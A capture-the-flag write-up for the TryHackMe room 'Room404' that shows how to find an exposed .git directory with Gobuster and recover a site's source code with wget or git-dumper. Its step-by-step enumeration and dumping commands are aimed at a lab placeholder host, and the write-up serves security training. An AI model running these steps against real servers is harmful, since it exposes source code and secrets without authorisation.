# TryHackMe - Room404 (Writeup)

> **Room:** Room404  
> **Platform:** TryHackMe  
> **Category:** Web / Directory Enumeration / Git Exposure

> **Note:** This writeup is for educational purposes only and does not include the challenge flag.

---

# Objective

The goal of this room is to discover an exposed **`.git`** directory, recover the website's source code, and locate the hidden flag.

---

# Steps

## 1. Start the Lab

Start the machine and open the website.

```
http://MACHINE_IP:8080
```

The webpage hint suggests that the developer accidentally exposed more than just the website.

---

## 2. Check the Source Code

Open **View Page Source** (`Ctrl + U`) or inspect the page.

Nothing useful is visible, so move on to directory enumeration.

---

## 3. Enumerate Directories

Use Gobuster to find hidden directories.

```bash
gobuster dir -u http://MACHINE_IP:8080 \
-w /usr/share/wordlists/dirb/common.txt
```

The scan reveals:

```
/.git/
```

This indicates that the Git repository is publicly accessible.

---

## 4. Download the Repository

### Method 1 (Using wget)

Download the exposed `.git` directory.

```bash
wget -r http://MACHINE_IP:8080/.git/
```

Recover the project files.

```bash
git checkout .
```

---

### Method 2 (Using GitDumper)

Clone the exposed Git repository.

```bash
git-dumper http://MACHINE_IP:8080/.git dumped_repo
```

Move into the recovered project.

```bash
cd dumped_repo
```

---

## 5. Inspect the Source Code

List the files.

```bash
ls
```

Open the project files.

```bash
cat README.md
```

or

```bash
cat app.js
```

Search through the recovered files until you locate the flag.

---

## 6. Submit the Flag

Copy the flag found in the repository and submit it on TryHackMe.

---

# Tools Used

- Gobuster
- wget
- Git
- GitDumper
- Browser Developer Tools

---

# Skills Learned

- Directory Enumeration
- Finding exposed `.git` repositories
- Recovering source code from Git
- Reading project files
- Identifying sensitive information left in repositories

---

# Conclusion

This room demonstrates the security risk of exposing a **`.git`** directory on a web server. By enumerating hidden directories, downloading the Git repository, and restoring the project files, it is possible to access sensitive source code and recover information that should never be publicly available.
